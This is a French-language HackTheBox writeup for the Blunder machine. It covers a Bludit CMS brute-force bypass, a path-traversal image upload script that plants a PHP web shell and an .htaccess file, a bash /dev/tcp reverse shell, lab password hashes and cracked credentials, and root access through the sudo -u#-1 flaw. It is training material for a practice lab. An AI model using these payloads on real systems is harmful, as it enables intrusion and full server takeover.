---
description: >-
  Blunder HackTheBox Easy Linux machine writeup covering Bludit CMS exploitation, Bypassing IP Blocking (X-Forwarded-For Header), Directory Traversal Image File Upload (Playing with .htaccess), and abusing sudo privilege (CVE-2019-14287), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Blunder HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Blunder" %}

{% hint style="warning" %}
**Skills:**

* Bludit CMS Exploitation
* Bypassing IP Blocking (X-Forwarded-For Header)
* Directory Traversal Image File Upload (Playing with .htaccess)
* Abusing sudo privilege (CVE-2019-14287)
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2452).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2453).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.10.191 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2454).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (80)

<figure><img src="../../../.gitbook/assets/image (2455).png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80 10.10.10.191 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2456).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/image (2457).png" alt=""><figcaption></figcaption></figure>

## Port 80 (Blunder):

<figure><img src="../../../.gitbook/assets/image (2458).png" alt=""><figcaption></figcaption></figure>

**Scan de répertoires**

Utilisez **Gobuster** pour trouver des répertoires intéressants :

```bash
gobuster dir -u http://blunder.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

* Résultat : Découverte du répertoire **/admin**.

<figure><img src="../../../.gitbook/assets/image (1080).png" alt=""><figcaption></figcaption></figure>

**Identification du CMS**

En accédant à **/admin**, le CMS Bludit (version **3.9.2**) est détecté.

<figure><img src="../../../.gitbook/assets/image (2460).png" alt="" width="360"><figcaption></figcaption></figure>

## **Exploitation de Bludit CMS**

<figure><img src="../../../.gitbook/assets/image (2459).png" alt=""><figcaption></figcaption></figure>

**Recherche de vulnérabilités**

Utilisez `searchsploit` pour trouver des vulnérabilités connues :

<figure><img src="../../../.gitbook/assets/image (2461).png" alt=""><figcaption></figcaption></figure>

#### Vulnerability détectée : **CVE-2019-17240**

{% hint style="info" %}
L'exploit vise à exploiter une vulnérabilité dans la mitigation des attaques par force brute sur Bludit, une plateforme CMS (Content Management System). La vulnérabilité, identifiée comme **CVE-2019-17240**, permet à un attaquant de contourner les protections contre les attaques par force brute mises en œuvre dans les versions de Bludit antérieures ou égales à la 3.9.2.
{% endhint %}

`searchsploit -m php/webapps/48942.py`

**Fichier texte trouvé**

Effectuez une recherche supplémentaire avec Gobuster :

```bash
gobuster dir -u http://blunder.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -x php,txt,html
```

<figure><img src="../../../.gitbook/assets/image (2462).png" alt=""><figcaption></figcaption></figure>

Contenu : Utilisateur identifié : **fergus**.

<figure><img src="../../../.gitbook/assets/{B797CE15-6304-497A-9945-8B747637D2B5}.png" alt="" width="375"><figcaption></figcaption></figure>

### Brute Force sur Bludit

Une fois l’utilisateur **fergus** découvert, utilisez un dictionnaire pour lancer une attaque par force brute :

```bash
python3 exploit.py -l http://blunder.htb/admin/ -u user.txt -p password.txt
```

Aucune correspondance trouvée avec le fichier **rockyou.txt**.

### **Dictionnaire personnalisé**

Utilisez **Cewl** pour générer un dictionnaire basé sur le site web :

```bash
cewl -u http://blunder.htb/ -w password.txt
```

<figure><img src="../../../.gitbook/assets/image (2463).png" alt="" width="563"><figcaption></figcaption></figure>

Relancez l’attaque brute force avec le dictionnaire personnalisé :

<figure><img src="../../../.gitbook/assets/image (2464).png" alt=""><figcaption></figcaption></figure>

* Mot de passe trouvé : `fergus:RolandDeschain`

<figure><img src="../../../.gitbook/assets/image (2465).png" alt=""><figcaption></figcaption></figure>

## Explotation Directory Traversal Image File Upload:

Une fois authentifié, ce CMS est vulnérable à une attaque de type **Directory Traversal** permettant l'upload de fichiers malveillants.

{% embed url="https://github.com/bludit/bludit/issues/1081" %}

{% hint style="info" %}
Nous pouvons spécifier l'emplacement du fichier téléchargé en modifiant la valeur du `uuid`, puis charger une image malveillante dans le dossier temporaire.
{% endhint %}

Après l'authentification, il est possible de télécharger un nouvel exploit via `searchsploit` dans `multiple/webapps/48701.txt`, qui fournit les étapes pour exploiter cette vulnérabilité.

<figure><img src="../../../.gitbook/assets/image (1094).png" alt=""><figcaption></figcaption></figure>

**Étapes pour l'exploitation**

<figure><img src="../../../.gitbook/assets/{72C127D6-9824-43EA-A632-E0DC0BF68275}.png" alt=""><figcaption></figcaption></figure>

1. **Créer un fichier malveillant** (`evil.png`) contenant du code PHP :

```bash
<?php
system($_GET['cmd']);
?>
```

2. **Modifier le script pour l'adapter à la situation** (adresse IP de la victime, nom d'utilisateur, mot de passe...).

<figure><img src="../../../.gitbook/assets/{D8DDEB4F-4F4A-48B0-B349-AEB393102303}.png" alt="" width="563"><figcaption></figcaption></figure>

3. **Exécuter l'exploit:**

Script Python d'exploitation :

```python
#!/usr/bin/env python3

import requests
import re
import argparse
import random
import string
import base64
from requests.exceptions import Timeout

url = 'http://blunder.htb/admin'  # CHANGE ME
username = 'fergus'  # CHANGE ME
password = 'RolandDeschain'  # CHANGE ME

# msfvenom -p php/reverse_php LHOST=127.0.0.1 LPORT=53 -f raw -b '"' > evil.png
# echo -e "<?php $(cat evil.png)" > evil.png
payload = 'evil.png'  # CREATE ME

#echo "RewriteEngine off" > .htaccess
#echo "AddType application/x-httpd-php .png" >> .htaccess
payload2 = '.htaccess'  # CREATE ME

def login(url,username,password):
    """ Log in with provided admin creds, grab the cookie once authenticated """

    session = requests.Session()
    login_page = session.get(url + "/admin/")
    csrf_token = re.search('input.+?name="tokenCSRF".+?value="(.+?)"',
                           login_page.text
                 ).group(1)
    cookie = ((login_page.headers["Set-Cookie"]).split(";")[0].split("=")[1])
    data = {"save":"",
            "password":password,
            "tokenCSRF":csrf_token,
            "username":username}
    headers = {"Origin":url,
               "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
               "Upgrade-Insecure-Requests":"1",
               "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:76.0) Gecko/20100101 Firefox/76.0",
               "Connection":"close",
               "Referer": url + "/admin/",
               "Accept-Language":"es-ES,es;q=0.8,en-US;q=0.5,en;q=0.3",
               "Accept-Encoding":"gzip, deflate",
               "Content-Type":"application/x-www-form-urlencoded"
    }
    cookies = {"BLUDIT-KEY":cookie}
    response = session.post(url + "/admin/",
                            data=data,
                            headers=headers,
                            cookies=cookies,
                            allow_redirects = False
               )

    print("cookie: " + cookie)
    return cookie

def get_csrf_token(url,cookie):
    """ Grab the CSRF token from an authed session """

    session = requests.Session()
    headers = {"Origin":url,
               "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
               "Upgrade-Insecure-Requests":"1",
               "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:76.0) Gecko/20100101 Firefox/76.0",
               "Connection":"close",
               "Referer":url + "/admin/",
               "Accept-Language":"es-ES,es;q=0.8,en-US;q=0.5,en;q=0.3",
               "Accept-Encoding":"gzip, deflate"}
    cookies = {"BLUDIT-KEY":cookie}
    response = session.get(url + "/admin/dashboard",
                           headers=headers,
                           cookies=cookies
               )
    csrf_token = response.text.split('var tokenCSRF = "')[1].split('"')[0]

    print("csrf_token: " + csrf_token)
    return csrf_token

def upload_evil_image(url, cookie, csrf_token, payload, override_uuid=False):
    """ Upload files required for to execute PHP from malicious image files. Payload and .htaccess """

    session = requests.Session()
    files= {"images[]": (payload,
                         open(payload, "rb"),
                         "multipart/form-data",
                         {"Content-Type": "image/png", "filename":payload}
                        )}
    if override_uuid:
        data = {"uuid": "../../tmp/temp",
                "tokenCSRF":csrf_token}
    else:
        # On the vuln app, this line occurs first:
        # Filesystem::mv($_FILES['images']['tmp_name'][$uuid], PATH_TMP.$filename);
        # Even though there is a file extension check, it won't really stop us
        # from uploading the .htaccess file.
        data = {"tokenCSRF":csrf_token}
    headers = {"Origin":url,
               "Accept":"*/*",
               "X-Requested-With":"XMLHttpRequest",
               "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:76.0) Gecko/20100101 Firefox/76.0",
               "Connection":"close",
               "Referer":url + "/admin/new-content",
               "Accept-Language":"es-ES,es;q=0.8,en-US;q=0.5,en;q=0.3",
               "Accept-Encoding":"gzip, deflate",
    }
    cookies = {"BLUDIT-KEY":cookie}
    response = session.post(url + "/admin/ajax/upload-images", data=data, files=files, headers=headers, cookies=cookies)
    print("Uploading payload: " + payload)

if __name__ == "__main__":
    cookie = login(url, username, password)
    token = get_csrf_token(url, cookie)
    upload_evil_image(url, cookie, token, payload, True)
    upload_evil_image(url, cookie, token, payload2)
```

<figure><img src="../../../.gitbook/assets/{1AACD0C9-340D-40EC-93C0-28DA7150E17B}.png" alt="" width="563"><figcaption></figcaption></figure>

4. **Accéder au fichier malveillant** : Une fois l'image téléchargée, il suffit de se rendre sur `/bl-content/tmp/temp/evil.png` pour exécuter des commandes.

<figure><img src="../../../.gitbook/assets/{C591FCB4-21A0-4572-8BCF-2A88FE3D06CE}.png" alt="" width="552"><figcaption></figcaption></figure>

5. **Écouter sur le port 443 avec Netcat** :

```bash
nc -nvlp 443
```

5. **Exécuter une reverse shell** :

```bash
bash -c "bash -i >%26 /dev/tcp/10.10.14.2/443 0>%261"
```

<figure><img src="../../../.gitbook/assets/image (1096).png" alt="" width="563"><figcaption></figcaption></figure>

**Gestion de la session terminal** :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege Escalation

En explorant les fichiers, on découvre un fichier `users.php` dans le dossier `databases` contenant des identifiants hachés pour les utilisateurs `fergus` et `admin` :

`admin:bfcc887f62e36ea019e3295aafb8a3885966e265`

`fergus:be5e169cdf51bd4c878ae89a0a89de9cc0c9d8c7`

<figure><img src="../../../.gitbook/assets/image (1097).png" alt=""><figcaption></figcaption></figure>

En utilisant CrackStation pour tenter de cracker ces hachages, il apparaît que ceux-ci ne sont pas reconnus.

<figure><img src="../../../.gitbook/assets/image (1098).png" alt=""><figcaption></figcaption></figure>

En revanche, à la racine du site internet, une version plus récente de Bludit est trouvée, contenant les mêmes fichiers de configuration, mais avec des identifiants différents :

<figure><img src="../../../.gitbook/assets/image (1099).png" alt="" width="497"><figcaption></figcaption></figure>

* **hugo** : `faca404fd5c0a31cf1897b823c695c85cffeb98d`

<figure><img src="../../../.gitbook/assets/image (1100).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{6D81EDBA-EE13-469E-A75C-1F071F4CF792}.png" alt=""><figcaption></figcaption></figure>

`hugo:Password120`

<figure><img src="../../../.gitbook/assets/image (1101).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag user.txt:

<figure><img src="../../../.gitbook/assets/{6122353D-C97D-44AC-8DD3-0FD4070F8DFB}.png" alt="" width="563"><figcaption></figcaption></figure>

### Abusing sudo privilege (CVE-2019-14287):

Lors de l'examen des privilèges sudo, nous avons découvert une configuration vulnérable dans le fichier sudoers. En utilisant la commande `sudo -l`, nous avons identifié un privilège qui permet de se connecter à tous les utilisateurs, sauf `root`, avec la commande `/bin/bash` :

<figure><img src="../../../.gitbook/assets/image (2466).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://www.exploit-db.com/exploits/47502" %}

Cette vulnérabilité affecte toutes les versions de sudo antérieures à la version 1.8.27.

Dans notre cas, la version de sudo est inférieure à 1.8.27, ce qui rend cette vulnérabilité exploitable.

<figure><img src="../../../.gitbook/assets/{BDCA0F7E-840F-4753-92E8-F314A655AEAF}.png" alt="" width="510"><figcaption></figcaption></figure>

Pour exploiter cette vulnérabilité, il suffit d'exécuter la commande suivante :

```bash
sudo -u#-1 /bin/bash
```

Cette commande permet d'exécuter une shell en tant que l'utilisateur `-1`, ce qui correspond à l'utilisateur `root`.

<figure><img src="../../../.gitbook/assets/image (2467).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2468).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{E30EC42C-0169-47C5-B755-64D22504FBB9}.png" alt="" width="532"><figcaption></figcaption></figure>
